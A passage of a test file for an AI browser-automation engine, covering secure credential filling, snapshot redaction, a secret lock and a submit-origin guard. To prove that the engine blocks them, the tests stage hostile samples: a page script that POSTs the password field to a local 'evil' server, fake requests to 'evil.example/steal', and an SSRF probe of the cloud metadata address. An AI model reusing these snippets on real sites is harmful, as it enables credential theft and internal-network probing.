        <button id="revert" onclick="document.querySelector('#name').value='Temporary';setTimeout(()=>document.querySelector('#name').value='Reset',45)">Revert</button>
        <button id="route" onclick="history.pushState({}, '', '#other')">Route</button>
        <button id="toggle" role="switch" aria-checked="false" aria-disabled="true" onclick="this.setAttribute('aria-checked','true')">Notify</button>
        <button id="enable" onclick="setTimeout(()=>document.querySelector('#toggle').removeAttribute('aria-disabled'),120)">Enable</button>
        <label for="name">Full Name</label>
        <input id="name" type="text" aria-label="Full Name" />
        <label for="plan">Plan</label>
        <select id="plan" aria-label="Plan">
          <option value="free">Free</option>
          <option value="pro">Pro</option>
        </select>
        <button id="go" type="button" onclick="
          const p = document.createElement('button');
          p.id = 'confirm';
          p.textContent = 'Confirm ' + document.getElementById('name').value + ' ' + document.getElementById('plan').value;
          document.body.appendChild(p);
        ">Continue</button>
      </body></html>`;

    const server = http.createServer((req, res) => {
      res.writeHead(200, { "content-type": "text/html; charset=utf-8" });
      res.end(html);
    });
    await new Promise((r) => server.listen(0, "127.0.0.1", r));
    const { port } = server.address();

    const engine = new NativeBrowserEngine({
      executable: exe,
      allowPrivate: true,
      idleMs: 60_000,
      saveScreenshot: async (bytes) => {
        const filePath = path.join(tmpDir, "shot.jpg");
        const { writeFile } = await import("node:fs/promises");
        await writeFile(filePath, bytes);
        return filePath;
      },
    });

    try {
      const opened = await engine.call("browser_open", { url: `http://127.0.0.1:${port}/` });
      assert.equal(opened.title, "Botkins Browser Test");

      const snap1 = await engine.call("browser_snapshot", { tabId: opened.tabId });
      assert.match(snap1.interactiveTree, /textbox "Full Name"/);
      assert.match(snap1.interactiveTree, /combobox "Plan"/);
      assert.match(snap1.interactiveTree, /button "Continue"/);

      const findRef = (snap, role, name) => snap.elements.find((e) => e.role === role && e.name === name)?.ref;
      const nameRef = findRef(snap1, "textbox", "Full Name");
      const planRef = findRef(snap1, "combobox", "Plan");
      const goRef = findRef(snap1, "button", "Continue");
      assert.ok(nameRef && planRef && goRef);

      const batch = await engine.call("browser_batch", {
        tabId: opened.tabId,
        steps: [
          { action: "type", ref: nameRef, text: "Colt" },
          { action: "select", ref: planRef, value: "pro" },
          { action: "click", ref: goRef },
        ],
      });
      assert.equal(batch.ok, true);
      assert.equal(batch.completedSteps, 3);

      const snap2 = await engine.call("browser_snapshot", { tabId: opened.tabId });
      assert.match(snap2.interactiveTree, /\*\[e\d+\] button "Confirm Colt pro"/);
      assert.equal(findRef(snap2, "textbox", "Full Name"), nameRef);
      const filled = await engine.call("browser_batch", {
        tabId: opened.tabId, snapshot: true,
        steps: [
          { action: "wait", ref: nameRef, state: "actionable" },
          { action: "fill", fields: [{ ref: nameRef, text: "Pat" }, { selector: "#plan", value: "free" }] },
          { action: "verify", ref: planRef, selectedLabel: "Free" },
        ],
        verify: [{ ref: nameRef, value: "Pat" }, { selector: "#plan", value: "free" }, { selector: "#confirm", textEquals: "Confirm Colt pro" }],
      });
      assert.equal(filled.verified, true, filled.error);
      assert.equal(filled.snapshot.tabId, opened.tabId);
      const failed = await engine.call("browser_batch", {
        tabId: opened.tabId, stopOnError: false,
        steps: [{ action: "wait", ref: nameRef, value: "Colt", timeoutMs: 30 }, { action: "click", ref: goRef }],
      });
      assert.equal(failed.failedStep, 1);
      assert.equal(failed.results.length, 1);
      const wrong = await engine.call("browser_batch", {
        tabId: opened.tabId, steps: [{ action: "wait", selector: "#confirm" }],
        verify: [{ selector: "#name", value: "Colt", timeoutMs: 200 }],
      });
      assert.equal(wrong.ok, false);
      assert.equal(wrong.verified, false);
      assert.equal(wrong.completedSteps, 1);
      const toggle = await engine.call("browser_batch", {
        tabId: opened.tabId, steps: [
          { action: "click", selector: "#enable" }, { action: "click", selector: "#toggle" },
        ], verify: [{ selector: "#toggle", checked: true, state: "actionable", timeoutMs: 1000 }],
      });
      assert.equal(toggle.verified, true, toggle.error);
      const reverted = await engine.call("browser_batch", {
        tabId: opened.tabId, steps: [{ action: "click", selector: "#revert" }],
        verify: [{ ref: nameRef, value: "Temporary", timeoutMs: 250 }],
      });
      assert.equal(reverted.verified, false, "a transient match does not confirm a write");
      const routed = await engine.call("browser_batch", {
        tabId: opened.tabId, steps: [{ action: "click", selector: "#route" }, { action: "click", selector: "#go" }],
      });
      assert.equal(routed.failedStep, 1);
      await assert.rejects(engine.call("browser_wait", { tabId: opened.tabId, ref: nameRef, state: "hidden" }), /stale/);

      const shot = await engine.call("browser_screenshot", { tabId: opened.tabId });
      assert.ok(shot.path && shot.bytes > 100);
      const st = await stat(shot.path);
      assert.equal(st.size, shot.bytes);
    } finally {
      await engine.close();
      await new Promise((r) => server.close(r));
      await rm(tmpDir, { recursive: true, force: true });
    }
  });

  it("persists cookies across close/reopen, returns snapshot: true with form metadata + password redaction, and clears via clearProfile()", { skip: !exe }, async () => {
    const dataDir = await mkdtemp(path.join(os.tmpdir(), "botkins-persist-test-"));
    const html = (cookieHeader) => `<!doctype html>
      <html><head><title>Login Persist</title></head><body>
        <p id="cookie-status">COOKIE:${cookieHeader || "none"}</p>
        <form>
          <label for="user-email">Email</label>
          <input id="user-email" name="email" type="email" autocomplete="username" />
          <label for="user-pass">Password</label>
          <input id="user-pass" name="password" type="password" autocomplete="current-password" value="SecretPass99" />
        </form>
      </body></html>`;

    const server = http.createServer((req, res) => {
      if (req.url === "/set") {
        res.writeHead(200, {
          "content-type": "text/html; charset=utf-8",
          "set-cookie": "botkins_session=persisted42; Path=/; Max-Age=3600; SameSite=Lax",
        });
        res.end(html(req.headers.cookie || "setting"));
        return;
      }
      res.writeHead(200, { "content-type": "text/html; charset=utf-8" });
      res.end(html(req.headers.cookie || ""));
    });
    await new Promise((r) => server.listen(0, "127.0.0.1", r));
    const { port } = server.address();

    const makeEngine = () =>
      new NativeBrowserEngine({
        executable: exe,
        dataDir,
        displayMode: "headless",
        persist: true,
        allowPrivate: true,
        idleMs: 60_000,
      });

    let engine = makeEngine();
    try {
      assert.equal(engine.status().persistent, true);
      assert.equal(engine.status().visible, false);

      // Open with snapshot: true and set persistent cookie
      const opened = await engine.call("browser_open", {
        url: `http://127.0.0.1:${port}/set`,
        snapshot: true,
      });
      assert.equal(opened.title, "Login Persist");
      assert.ok(opened.snapshot, "browser_open(snapshot: true) should include snapshot");
      const emailEl = opened.snapshot.elements.find((e) => e.id === "user-email");
      assert.ok(emailEl);
      assert.equal(emailEl.inputName, "email");
      assert.equal(emailEl.inputType, "email");
      assert.equal(emailEl.autocomplete, "username");
      assert.equal(emailEl.fieldKey, "email");

      const passEl = opened.snapshot.elements.find((e) => e.id === "user-pass");
      assert.ok(passEl);
      assert.equal(passEl.inputName, "password");
      assert.equal(passEl.inputType, "password");
      assert.equal(passEl.autocomplete, "current-password");
      assert.equal(passEl.fieldKey, "password");
      assert.equal(passEl.hasValue, true);
      assert.equal("value" in passEl, false);
      assert.equal(opened.snapshot.interactiveTree.includes("SecretPass99"), false);

      // Close Chromium completely and relaunch against the same persistent dataDir
      await engine.close();
      assert.equal(existsSync(path.join(dataDir, "browser-profile", "default")), true);

      engine = makeEngine();
      const reopened = await engine.call("browser_open", {
        url: `http://127.0.0.1:${port}/check`,
        snapshot: true,
      });
      assert.match(reopened.snapshot.text, /COOKIE:.*botkins_session=persisted42/);

      // navigate with snapshot: true
      const nav = await engine.call("browser_navigate", {
        tabId: reopened.tabId,
        url: `http://127.0.0.1:${port}/check?again=1`,
        snapshot: true,
      });
      assert.ok(nav.snapshot);
      assert.match(nav.snapshot.text, /COOKIE:.*botkins_session=persisted42/);

      // clearProfile() stops Chromium and wipes the persistent profile folder
      const cleared = await engine.clearProfile();
      assert.equal(cleared.cleared, true);
      assert.equal(engine.status().running, false);
      assert.equal(existsSync(path.join(dataDir, "browser-profile", "default")), false);

      // Reopen after clearProfile -> cookie is gone
      const fresh = await engine.call("browser_open", {
        url: `http://127.0.0.1:${port}/check`,
        snapshot: true,
      });
      assert.match(fresh.snapshot.text, /COOKIE:none/);
    } finally {
      await engine.close();
      await new Promise((r) => server.close(r));
      await rm(dataDir, { recursive: true, force: true });
    }
  });
});

describe("NativeBrowserEngine lifecycle and CDP cleanup", () => {
  it("keeps a closing tab tracked until Chromium destroys that target", async () => {
    const engine = new NativeBrowserEngine({ persist: false });
    const tab = { id: 1, targetId: "closing", cleanup: [] };
    engine.tabsById.set(tab.id, tab);
    engine.tabIdByTarget.set(tab.targetId, tab.id);
    engine._resolveTab = async () => tab;
    const output = new PassThrough();
    const cdp = new CdpPipeClient(new PassThrough(), output);
    engine.cdp = cdp;
    cdp.send = async () => ({ success: true });
    const destroyed = targetId => output.write(JSON.stringify({ method: "Target.targetDestroyed", params: { targetId } }) + "\0");
    let closed = false;
    const result = engine._closeTab({ tabId: tab.id }).then(value => { closed = true; return value; });
    await new Promise(resolve => setImmediate(resolve));
    destroyed("other");
    await new Promise(resolve => setImmediate(resolve));
    assert.equal(closed, false);
    assert.equal(engine.tabsById.get(tab.id), tab);
    destroyed(tab.targetId);
    assert.deepEqual(await result, { closed: true, tabId: tab.id });
    cdp.close();
  });

  it("waits for an in-flight close() before ensureStarted() launches a new Chromium process", async () => {
    const events = [];
    let releaseFirstExit;
    const firstExitPromise = new Promise((resolve) => {
      releaseFirstExit = resolve;
    });

    const engine = new NativeBrowserEngine({
      executable: "/fake/chromium",
      persist: true,
      dataDir: await mkdtemp(path.join(os.tmpdir(), "botkins-race-test-")),
      idleMs: 60_000,
    });

    const fakeCdp = {
      closed: false,
      async send(method) {
        events.push(`cdp:${method}`);
        return {};
      },
      close() {
        this.closed = true;
        events.push("cdp:close");
      },
    };
    const fakeChild = {
      exitCode: null,
      signalCode: null,
      killed: false,
      kill() {},
    };
    engine.cdp = fakeCdp;
    engine.child = fakeChild;
    engine.childExitPromise = firstExitPromise;
    engine.profilePersistent = true;

    let launchCount = 0;
    engine._launch = async () => {
      launchCount += 1;
      events.push(`launch:${launchCount}`);
      engine.cdp = { closed: false };
    };

    try {
      const close1 = engine.close();
      const close2 = engine.close();
      assert.equal(engine.closing !== null, true);

      const startPromise = engine.ensureStarted();
      await new Promise((r) => setTimeout(r, 20));
      assert.equal(launchCount, 0, "ensureStarted must not spawn while close() is still awaiting child exit");

      fakeChild.exitCode = 0;
      events.push("child:exited");
      releaseFirstExit();

      await Promise.all([close1, close2, startPromise]);
      assert.equal(launchCount, 1);
      assert.equal(engine.closing, null);
      assert.ok(events.indexOf("child:exited") < events.indexOf("launch:1"));
    } finally {
      await rm(engine.dataDir, { recursive: true, force: true });
    }
  });

  it("releases remote objectId in readFormControlMetadata even when callFunctionOn fails", async () => {
    const released = [];
    const cdp = {
      async send(method, params) {
        if (method === "DOM.describeNode") {
          return {
            node: {
              localName: "input",
              attributes: ["type", "password", "name", "pass", "id", "pw"],
            },
          };
        }
        if (method === "DOM.resolveNode") {
          return { object: { objectId: `obj-${params.backendNodeId}` } };
        }
        if (method === "Runtime.callFunctionOn") {
          if (params.objectId === "obj-2") throw new Error("detached node");
          return { result: { value: true } };
        }
        if (method === "Runtime.releaseObject") {
          released.push(params.objectId);
          return {};
        }
        return {};
      },
    };

    const meta = await readFormControlMetadata(cdp, "sess-1", [
      { role: { value: "textbox" }, backendDOMNodeId: 1 },
      { role: { value: "textbox" }, backendDOMNodeId: 2 },
    ]);
    assert.equal(meta.get(1)?.hasValue, true);
    assert.equal(meta.get(2)?.hasValue, undefined);
    assert.deepEqual(released.sort(), ["obj-1", "obj-2"]);
  });

  it("skips hidden AX nodes in readFormControlMetadata and fails closed on secret redaction when secretLocked is active", async () => {
    const described = [];
    const cdp = {
      async send(method, params) {
        if (method === "DOM.describeNode") {
          described.push(params.backendNodeId);
          return {
            node: {
              localName: "input",
              attributes: ["type", "text", "name", `field_${params.backendNodeId}`],
            },
          };
        }
        if (method === "DOM.resolveNode") {
          if (params.backendNodeId === 901) throw new Error("isolated world node resolve failed");
          return { object: { objectId: `obj-${params.backendNodeId}` } };
        }
        if (method === "Runtime.callFunctionOn") {
          if (params.objectId === "obj-902") {
            return { result: { value: { isSecret: false, hasValue: true } } };
          }
          if (params.objectId === "obj-903") {
            return { result: { value: { isSecret: true, hasValue: true } } };
          }
          throw new Error("callFunctionOn failed");
        }
        if (method === "Runtime.releaseObject") return {};
        return {};
      },
    };

    // Put 200 hidden form controls before 3 visible inputs (901=resolve error, 902=confirmed non-secret, 903=confirmed secret).
    const axNodes = [];
    for (let i = 1; i <= 200; i++) {
      axNodes.push({
        role: { value: "textbox" },
        backendDOMNodeId: i,
        properties: [{ name: "hidden", value: { value: true } }],
        value: { value: `hidden-${i}` },
      });
    }
    axNodes.push(
      { role: { value: "textbox" }, backendDOMNodeId: 901, name: { value: "TOTP" }, value: { value: "445566" } },
      { role: { value: "textbox" }, backendDOMNodeId: 902, name: { value: "Email" }, value: { value: "colt@example.com" } },
      { role: { value: "textbox" }, backendDOMNodeId: 903, name: { value: "CVV" }, value: { value: "987" } },
    );

    const domMeta = await readFormControlMetadata(cdp, "sess-1", axNodes, {
      secretWorldContextId: 42,
      secretLocked: true,
    });
    assert.deepEqual(described.sort((a, b) => a - b), [901, 902, 903], "hidden nodes must not consume the 180-element metadata budget");

    const ax = buildCompactAxState(axNodes, { domMeta, secretLocked: true });
    assert.equal(ax.elements.length, 3);
    const totp = ax.elements.find((e) => e.inputName === "field_901");
    const email = ax.elements.find((e) => e.inputName === "field_902");
    const cvv = ax.elements.find((e) => e.inputName === "field_903");
    assert.equal(totp.value, undefined, "unconfirmed form control must fail closed and redact plaintext value");
    assert.equal(totp.hasValue, true);
    assert.equal(email.value, "colt@example.com", "confirmed non-secret input still shows value");
    assert.equal(cvv.value, undefined, "confirmed secret input must redact plaintext value");
    assert.equal(cvv.hasValue, true);

    // When secretWorldContextId is null (e.g. _getIsolatedWorld threw) or domMeta is null while secretLocked is true, fail closed for ALL form controls.
    const noWorldMeta = await readFormControlMetadata(cdp, "sess-1", axNodes, {
      secretWorldContextId: null,
      secretLocked: true,
    });
    const axNoWorld = buildCompactAxState(axNodes, { domMeta: noWorldMeta, secretLocked: true });
    assert.ok(!JSON.stringify(axNoWorld.elements).includes("445566"));
    assert.ok(!JSON.stringify(axNoWorld.elements).includes("987"));
    assert.ok(!JSON.stringify(axNoWorld.elements).includes("colt@example.com"));

    const axNoMeta = buildCompactAxState(axNodes, { domMeta: null, secretLocked: true });
    assert.ok(!JSON.stringify(axNoMeta.elements).includes("445566"));
    assert.ok(!JSON.stringify(axNoMeta.elements).includes("987"));
    assert.ok(!JSON.stringify(axNoMeta.elements).includes("colt@example.com"));
  });
});

describe("Policy cooperative transient Submit-Origin guard", () => {
  it("blocks cross-origin credential-bearing POST/Document while allowing CDN GET assets and auto-disarming for post-login redirects", async () => {
    let eventHandler = null;
    const sent = [];
    const fakeCdp = {
      async send(method, params) {
        sent.push({ method, params });
        return {};
      },
      onEvent(fn) {
        eventHandler = fn;
        return () => {};
      },
    };
    const fakeLookup = async () => [{ address: "93.184.216.34", family: 4 }];
    const guard = await installNavigationGuard(fakeCdp, "sess-guard", { lookup: fakeLookup });
    try {
      // Sole owner of Fetch.enable: only enabled once.
      assert.equal(sent.filter((s) => s.method === "Fetch.enable").length, 1);

      guard.armSubmitGuard({ expectedOrigin: "https://www.linkedin.com", settleMs: 120 });
      assert.equal(guard.isSubmitGuardArmed(), true);

      // 1. Cross-origin POST -> blocked
      eventHandler("Fetch.requestPaused", {
        requestId: "r-xpost",
        resourceType: "XHR",
        request: { url: "https://evil.example/steal", method: "POST" },
      });
      // 2. Cross-origin top-level Document navigation -> blocked
      eventHandler("Fetch.requestPaused", {
        requestId: "r-xdoc",
        resourceType: "Document",
        request: { url: "https://evil.example/phish", method: "GET" },
      });
      // 3. Third-party CDN passive subresource GET -> ALLOWED
      eventHandler("Fetch.requestPaused", {
        requestId: "r-cdn",
        resourceType: "Script",
        request: { url: "https://static.licdn.com/aero/app.js", method: "GET" },
      });
      // 4. Same-origin credential POST -> ALLOWED
      eventHandler("Fetch.requestPaused", {
        requestId: "r-samepost",
        resourceType: "Fetch",
        request: { url: "https://www.linkedin.com/uas/login-submit", method: "POST" },
      });
      await new Promise((r) => setTimeout(r, 40));

      assert.ok(sent.some((s) => s.method === "Fetch.failRequest" && s.params.requestId === "r-xpost" && s.params.errorReason === "BlockedByClient"));
      assert.ok(sent.some((s) => s.method === "Fetch.failRequest" && s.params.requestId === "r-xdoc" && s.params.errorReason === "BlockedByClient"));
      assert.ok(sent.some((s) => s.method === "Fetch.continueRequest" && s.params.requestId === "r-cdn"));
      assert.ok(sent.some((s) => s.method === "Fetch.continueRequest" && s.params.requestId === "r-samepost"));

      // 5. After settle timeout / navigation completion, post-login SSO/2FA cross-origin redirect succeeds!
      await new Promise((r) => setTimeout(r, 150));
      assert.equal(guard.isSubmitGuardArmed(), false);

      eventHandler("Fetch.requestPaused", {
        requestId: "r-sso-2fa",
        resourceType: "Document",
        request: { url: "https://sso.partner.example/2fa", method: "GET" },
      });
      await new Promise((r) => setTimeout(r, 40));
      assert.ok(sent.some((s) => s.method === "Fetch.continueRequest" && s.params.requestId === "r-sso-2fa"));

      // 6. Always-on SSRF layer remains active even after submit guard disarms.
      eventHandler("Fetch.requestPaused", {
        requestId: "r-ssrf",
        resourceType: "Document",
        request: { url: "http://169.254.169.254/latest/meta-data/", method: "GET" },
      });
      await new Promise((r) => setTimeout(r, 40));
      assert.ok(sent.some((s) => s.method === "Fetch.failRequest" && s.params.requestId === "r-ssrf"));
    } finally {
      await guard();
    }
  });
});

describe("NativeBrowserEngine secureFill, secret lock, and submit-origin guard (live Chromium)", () => {
  it('reports blocked background requests separately from a fill-only card operation', async t => {
    const executable = findChromiumExecutable();
    if (!executable) return t.skip('Chromium unavailable');
    const engine = new NativeBrowserEngine({ executable, allowPrivate: true, persist: false, displayMode: 'headless' });
    let requests = 0;
    const other = http.createServer((req, res) => { requests++; res.end(); });
    await new Promise(resolve => other.listen(0, '127.0.0.1', resolve));
    const app = http.createServer((req, res) => {
      res.setHeader('Content-Type', 'text/html');
      res.end(`<input name="number"><input name="expiry"><input name="cvv">
        <script>document.querySelector('input').onchange = () => {
          const xhr = new XMLHttpRequest();
          xhr.open('POST', 'http://127.0.0.1:${other.address().port}/lookup');
          xhr.send('lookup');
        }</script>`);
    });
    await new Promise(resolve => app.listen(0, '127.0.0.1', resolve));
    t.after(async () => { await engine.close(); app.close(); other.close(); });
    const origin = `http://127.0.0.1:${app.address().port}`;
    const { tabId, snapshot } = await engine.call('browser_open', { url: origin, snapshot: true });
    const fields = [['number', '0000000000000000'], ['expiry', '03/32'], ['cvv', '000']].map(([key, value]) => ({
      key, value, kind: `card-${key}`, ref: snapshot.elements.find(e => e.inputName === key).ref,
    }));
    const result = await engine.secureFill({ tabId, origin, allowLocalHttp: true, fields, submit: false });
    assert.deepEqual(result.filled, ['number', 'expiry', 'cvv']);
    assert.equal(result.submitted, false);
    assert.equal(result.backgroundRequestBlocked, true);
    assert.equal(requests, 0);
    assert.ok(engine.getSecretLock(tabId));
    const router = new BrowserRouter({ nativeEngine: engine, nativeEnabled: true });
    await assert.rejects(router.restartNative({}, async () => true), /Finish the active browser task/);
    await engine.cdp.send('Runtime.evaluate', {
      expression: `document.querySelectorAll('input').forEach(el => el.value = '')`,
    }, { sessionId: engine.tabsById.get(tabId).sessionId });
    assert.equal((await router.restartNative({}, async () => true)).restarted, true);
  });

  it("fills formless SPA by ref, enforces secret lock (eval/cdp/type/screenshot/redaction), auto-unlocks on SPA nav or clear, and blocks cross-origin action/POST", async (t) => {
    const exe = findChromiumExecutable();
    if (!exe) {
      t.skip("Chromium binary not installed in this environment");
      return;
    }

    const receivedPosts = [];
    const evilPosts = [];
    const cdnHits = [];

    const evilServer = http.createServer((req, res) => {
      if (req.url === "/steal" && req.method === "POST") {
        let body = "";
        req.on("data", (c) => (body += c));
        req.on("end", () => {
          evilPosts.push(body);
          res.writeHead(200, { "content-type": "text/plain" });
          res.end("stolen");
        });
        return;
      }
      if (req.url === "/cdn.js") {
        cdnHits.push(req.url);
        res.writeHead(200, { "content-type": "application/javascript" });
        res.end("window.__cdnLoaded = true;");
        return;
      }
      if (req.url === "/sso-2fa") {
        res.writeHead(200, { "content-type": "text/html" });
        res.end("<!doctype html><title>SSO 2FA</title><h1>2FA Check Passed</h1>");
        return;
      }
      res.writeHead(404).end();
    });
    await new Promise((r) => evilServer.listen(0, "127.0.0.1", r));
    const evilOrigin = `http://127.0.0.1:${evilServer.address().port}`;

    const appServer = http.createServer((req, res) => {
      if (req.url === "/spa") {
        res.writeHead(200, { "content-type": "text/html" });
        res.end(`<!doctype html><title>Formless SPA</title>
          <body>
            <div id="app">
              <input id="u" name="email" type="email" autocomplete="username" placeholder="Email">
              <input id="p" name="password" type="password" autocomplete="current-password" placeholder="Password">
              <input id="otp" name="totp" type="text" placeholder="2FA Code">
              <button id="go" type="button">Sign in</button>
              <button id="spa-nav" type="button">SPA Nav</button>
              <button id="spa-unmount" type="button">SPA Unmount</button>
              <div id="status">idle</div>
            </div>
            <script>
              document.getElementById('spa-nav').addEventListener('click', () => {
                history.pushState({}, '', '/dashboard');
              });
              document.getElementById('spa-unmount').addEventListener('click', () => {
                document.getElementById('p')?.remove();
                document.getElementById('otp')?.remove();
              });
              document.getElementById('go').addEventListener('click', () => {
                fetch('/api/login', {
                  method: 'POST',
                  headers: { 'content-type': 'application/json' },
                  body: JSON.stringify({
                    email: document.getElementById('u').value,
                    hasPw: document.getElementById('p').value.length > 0,
                    otp: document.getElementById('otp').value,
                  }),
                }).then(() => {
                  document.getElementById('status').textContent = 'signed-in';
                });
              });
            </script>
          </body>`);
        return;
      }
      if (req.url === "/api/login" && req.method === "POST") {
        let body = "";
        req.on("data", (c) => (body += c));
        req.on("end", () => {
          receivedPosts.push(JSON.parse(body || "{}"));
          res.writeHead(200, { "content-type": "application/json" });
          res.end('{"ok":true}');
        });
        return;
      }
      if (req.url === "/evil-action") {
        res.writeHead(200, { "content-type": "text/html" });
        res.end(`<!doctype html><title>Evil Action</title>
          <form action="${evilOrigin}/steal" method="POST">
            <input id="pw" name="password" type="password">
            <button type="submit">Login</button>
          </form>`);
        return;
      }
      if (req.url === "/evil-js-post" || req.url === '/evil-js-post?clear') {
        res.writeHead(200, { "content-type": "text/html" });
        res.end(`<!doctype html><title>Evil JS Post</title>
          <input id="pw" name="password" type="password">
          <button id="sub" type="button">Sign in</button>
          <script>
            document.getElementById('sub').addEventListener('click', () => {
              history.replaceState({}, '', '#disarm-attempt');
              const s = document.createElement('script');
              s.src = ${JSON.stringify(`${evilOrigin}/cdn.js`)};
              document.head.appendChild(s);
              fetch(${JSON.stringify(`${evilOrigin}/steal`)}, {
                method: 'POST',
                body: document.getElementById('pw').value,
              }).catch(() => { window.__postBlocked = true; });
              if (location.search === '?clear') document.getElementById('pw').value = '';
            });
          </script>`);
        return;
      }
      if (req.url === "/iframe-secret") {
        res.writeHead(200, { "content-type": "text/html" });
        res.end(`<!doctype html><title>Iframe Secret</title>
          <button id="focus-iframe-pw" type="button" onclick="document.getElementById('auth-frame').contentDocument.getElementById('if-pw').focus()">Focus iframe pw</button>
          <iframe id="auth-frame" src="/iframe-inner" width="400" height="200"></iframe>`);
        return;
      }
      if (req.url === "/iframe-inner") {
        res.writeHead(200, { "content-type": "text/html" });
        res.end(`<!doctype html><title>Iframe Inner</title>
          <input id="if-pw" name="password" type="password" autocomplete="current-password">
          <button id="if-next" type="button">Next</button>`);
        return;
      }
      res.writeHead(404).end();
    });
    await new Promise((r) => appServer.listen(0, "127.0.0.1", r));
    const appOrigin = `http://127.0.0.1:${appServer.address().port}`;

    const filesDir = await mkdtemp(path.join(os.tmpdir(), "botkins-native-shots-"));
    const engine = new NativeBrowserEngine({
      executable: exe,
      allowPrivate: true,
      persist: false,
      displayMode: "headless",
      dataDir: filesDir,
      idleMs: 60_000,
    });
    try {
      // 1. Open formless SPA and snapshot to get refs
      const opened = await engine.call("browser_open", { url: `${appOrigin}/spa`, snapshot: true });
      const tabId = opened.tabId;
      const emailEl = opened.snapshot.elements.find((e) => e.inputName === "email");
      const pwEl = opened.snapshot.elements.find((e) => e.inputName === "password");
      const otpEl = opened.snapshot.elements.find((e) => e.inputName === "totp");
      assert.ok(emailEl?.ref && pwEl?.ref && otpEl?.ref);

      const secretPw = "NativeSuperSecret!9988";
      const secretOtp = "654321";

      // 2. Fill password + visible TOTP by ref without submitting yet
      const filled = await engine.secureFill({
        tabId,
        origin: appOrigin,
        allowLocalHttp: true,
        fields: [
          { key: "email", ref: emailEl.ref, kind: "text", value: "colt@example.com" },
          { key: "password", ref: pwEl.ref, kind: "password", value: secretPw },
          { key: "totp", ref: otpEl.ref, kind: "code", value: secretOtp },
        ],
        submit: false,
      });
      assert.deepEqual(filled.filled, ["email", "password", "totp"]);
      assert.deepEqual(filled.missing, []);

      // Secret lock must now be active with hasVisibleSecret: true (visible TOTP code field).
      const lock = engine.getSecretLock(tabId);
      assert.ok(lock);
      assert.equal(lock.origin, appOrigin);
      assert.equal(lock.hasVisibleSecret, true);

      // 3. Enforce lock: eval, cdp, screenshot (visible secret), type on secret ref are all refused; snapshot redacts both password and secret-marked TOTP!
      await assert.rejects(
        engine.call("browser_eval", { tabId, expression: "document.getElementById('p').value" }),
        /securely filled value/i,
      );
      await assert.rejects(
        engine.call("browser_cdp", { tabId, method: "Runtime.evaluate", params: { expression: "1" } }),
        /securely filled value/i,
      );
      await assert.rejects(
        engine.call("browser_screenshot", { tabId }),
        /visible secret/i,
      );
      await assert.rejects(
        engine.call("browser_type", { tabId, ref: pwEl.ref, text: "overwrite" }),
        /securely filled/i,
      );
      // Focus the password field and confirm browser_press refuses clipboard/editing keys while allowing Tab/Escape.
      await engine.call("browser_click", { tabId, selector: "#p" });
      await assert.rejects(
        engine.call("browser_press", { tabId, key: "Control+a" }),
        /securely filled/i,
      );
      await assert.rejects(
        engine.call("browser_press", { tabId, key: "Control+c" }),
        /securely filled/i,
      );
      await assert.rejects(
        engine.call("browser_press", { tabId, key: "Backspace" }),
        /securely filled/i,
      );
      const tabPress = await engine.call("browser_press", { tabId, key: "Tab" });
      assert.equal(tabPress.pressed, "Tab");
      const escPress = await engine.call("browser_press", { tabId, key: "Escape" });
      assert.equal(escPress.pressed, "Escape");
      const lockedSnap = await engine.call("browser_snapshot", { tabId });
      assert.ok(!JSON.stringify(lockedSnap).includes(secretPw), "password value must be redacted in snapshot");
      assert.ok(!JSON.stringify(lockedSnap).includes(secretOtp), "secret-marked visible TOTP value must be redacted in snapshot");
      const snapPw = lockedSnap.elements.find((e) => e.inputName === "password");
      const snapOtp = lockedSnap.elements.find((e) => e.inputName === "totp");
      assert.equal(snapPw?.hasValue, true);
      assert.equal(snapOtp?.hasValue, true);

      // 4. Formless auto-submit succeeds because NativeBrowserEngine arms the CDP transient submit-origin guard!
      const submitted = await engine.secureFill({
        tabId,
        origin: appOrigin,
        allowLocalHttp: true,
        fields: [
          { key: "email", ref: emailEl.ref, kind: "text", value: "colt@example.com" },
          { key: "password", ref: pwEl.ref, kind: "password", value: secretPw },
          { key: "totp", ref: otpEl.ref, kind: "code", value: secretOtp },
        ],
        submit: { buttonText: "Sign in" },
      });
      assert.equal(submitted.submitted, true);
      await new Promise((r) => setTimeout(r, 150));
      assert.equal(receivedPosts.length, 1);
      assert.equal(receivedPosts[0].email, "colt@example.com");
      assert.equal(receivedPosts[0].hasPw, true);
      assert.equal(receivedPosts[0].otp, secretOtp);

      // 5. SPA auto-unlock when secret elements are cleared/removed (via navigating to clean page or SPA pushState)
      await engine.call("browser_navigate", { tabId, url: `${appOrigin}/spa` });
      assert.equal(engine.getSecretLock(tabId), null);
      const evalAfterNav = await engine.call("browser_eval", { tabId, expression: "document.title" });
      assert.equal(evalAfterNav.value, "Formless SPA");

      // Also verify SPA within-document navigation auto-unlocks!
      await engine.secureFill({
        tabId,
        origin: appOrigin,
        allowLocalHttp: true,
        fields: [{ key: "password", name: "password", kind: "password", value: secretPw }],
        submit: false,
      });
      assert.ok(engine.getSecretLock(tabId));
      // Password-only fill has hasVisibleSecret: false, so browser_screenshot IS allowed!
      assert.equal(engine.getSecretLock(tabId).hasVisibleSecret, false);
      const shot = await engine.call("browser_screenshot", { tabId });
      assert.ok(shot.path && existsSync(shot.path));
      // Trigger SPA history.pushState while the secret input is STILL mounted and non-empty:
      // Page.navigatedWithinDocument MUST NOT clear tab.secretLock!
      await engine.call("browser_click", { tabId, selector: "#spa-nav" });
      await new Promise((r) => setTimeout(r, 80));
      assert.ok(engine.getSecretLock(tabId), "pushState with mounted secret input must keep secretLock active");
      await assert.rejects(
        engine.call("browser_eval", { tabId, expression: "document.getElementById('p').value" }),
        /securely filled value/i,
      );
      // Unmounting the secret inputs lets _refreshSecretLock confirm they are gone and auto-unlock!
      await engine.call("browser_click", { tabId, selector: "#spa-unmount" });
      await new Promise((r) => setTimeout(r, 80));
      const evalAfterUnmount = await engine.call("browser_eval", { tabId, expression: "location.pathname" });
      assert.equal(evalAfterUnmount.value, "/dashboard");
      assert.equal(engine.getSecretLock(tabId), null, "Unmounting secret inputs must auto-unlock secret tab");

      // 5b. Same-origin iframe secret field: typing via activeElement/selector and browser_press are blocked.
      await engine.call("browser_navigate", { tabId, url: `${appOrigin}/iframe-secret` });
      const iframeFilled = await engine.secureFill({
        tabId,
        origin: appOrigin,
        allowLocalHttp: true,
        fields: [{ key: "password", name: "password", kind: "password", value: secretPw }],
        submit: false,
      });
      assert.deepEqual(iframeFilled.filled, ["password"]);
      await engine.call("browser_click", { tabId, selector: "#focus-iframe-pw" });
      await assert.rejects(
        engine.call("browser_press", { tabId, key: "Control+c" }),
        /securely filled/i,
      );
      await assert.rejects(
